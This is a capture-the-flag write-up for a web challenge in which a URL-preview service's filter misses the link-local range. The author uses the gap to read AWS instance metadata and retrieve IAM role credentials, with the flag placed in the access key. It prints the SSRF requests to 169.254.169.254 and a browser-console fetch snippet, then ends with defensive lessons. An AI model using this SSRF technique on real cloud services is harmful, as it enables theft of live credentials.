---
event: POCTF 2026
category: Web
wave: 6
points: 141
status: solved
date: 2026-11-27
tags:
  - ctf/poctf
---

# The Interior Route

> [!info] Challenge
> **POCTF 2026** · Web · Wave 6 · 141 pts
> A URL-preview service that fetches a URL server-side and returns a snippet of the response body. It trusts user input and runs on infrastructure "provisioned the standard way." It swears it cannot reach any private network. The flag is sitting on something the preview service shouldn't be able to see.

*Challenge page*

![Challenge page|700](W6-the%20interior%20route_1.png)

<br>

> [!quote] Given
> - `POST /challenges/the-interior-route/preview` with JSON `{ "url": "..." }`, returns the fetched body.
> - "Provisioned the standard way" + "cannot reach any private network" → a cloud box with an SSRF filter.

---

## 1 · Probe the filter

The service returns the *body*, so it is a readable SSRF. Testing a spread of URLs shows exactly what the filter does and doesn't cover:

| URL | Result |
|---|---|
| `https://example.com` | canned demo stub (external URLs aren't really fetched) |
| `http://127.0.0.1/` | same demo stub (loopback blocked / stubbed) |
| `http://2852039166/` (decimal 169.254.169.254) | demo stub (didn't reach it) |
| **`http://169.254.169.254/`** | **real upstream 404** — actually fetched |

That real 404 is the tell. The filter blocks loopback and RFC-1918, but it **forgot the link-local range `169.254.0.0/16`**, which is exactly where the cloud metadata service lives. The plain dotted form is the one that reaches it (the integer/hex encodings fell through to the stub here).

---

## 2 · Walk the AWS instance metadata

"The standard way" is AWS, so the metadata tree at `169.254.169.254` is in play. Walk the IAM path:

```
GET http://169.254.169.254/latest/meta-data/iam/security-credentials/
  -> poctf-service-role

GET http://169.254.169.254/latest/meta-data/iam/security-credentials/poctf-service-role
```

> [!success] Stolen role credentials
> ```json
> {
>   "Code": "Success",
>   "Type": "AWS-HMAC",
>   "AccessKeyId": "POCTF{84.1511.a4cb4294411e919d.3EYLAYRGBQNIQREGNAMCSF6ZDZ}",
>   "SecretAccessKey": "AAAAAAAAAAAAAAAA/AAAAAAAAAAAAAAAAAAAAAAA",
>   "Token": "AAAAAAAAAAAAA",
>   "Expiration": "2026-10-25T21:00:00Z"
> }
> ```

The flag is planted where a real attacker would find live AWS keys: the `AccessKeyId` of the instance role's temporary credentials. (The metadata mock was flaky on some paths — a couple of reads timed out and just needed a retry.)

Done entirely from the browser console on the challenge page, since the service does the fetching server-side:

```js
const preview = (url) =>
  fetch('/challenges/the-interior-route/preview', {
    method: 'POST', headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ url }),
  }).then(r => r.json());

await preview('http://169.254.169.254/latest/meta-data/iam/security-credentials/');          // role name
await preview('http://169.254.169.254/latest/meta-data/iam/security-credentials/poctf-service-role'); // creds + flag
```

---

## 🚩 Flag

> [!check] Solved
> `POCTF{84.1511.a4cb4294411e919d.3EYLAYRGBQNIQREGNAMCSF6ZDZ}`

---

## 💡 Lessons

> [!tip]- Click to expand
> - **SSRF to cloud metadata.** A server that fetches user-supplied URLs and returns the body can be pointed at `169.254.169.254`, the AWS instance metadata endpoint, which hands out the instance role's temporary IAM credentials to anyone who can make the request. That is the highest-impact SSRF target on a cloud box.
> - **The classic filter gap.** Deny-lists that cover `127.0.0.0/8` and RFC-1918 (`10/8`, `172.16/12`, `192.168/16`) but miss link-local `169.254.0.0/16` leave the metadata service exposed. Block link-local explicitly, or better, deny by default and allow only an explicit list of destinations.
> - **Recon tells.** The service really fetched link-local (a genuine upstream status) while returning a fabricated stub for external and loopback URLs. Differential responses map the filter for you. "Provisioned the standard way" is a nudge toward AWS metadata.
> - **Defence in depth.** Require IMDSv2 (a PUT-issued session token header) so a blind GET can't read credentials; give the instance role least privilege; and don't let a preview service resolve-and-fetch arbitrary hosts.
> - Related: [[W1-The Shape of Query]], [[W2-Poisoned Well]], [[W3-No Structure Required]], [[W4-The Logic Inside]], [[W5-The Apparatus, Levitation]], [[W7-Between the Lines]]
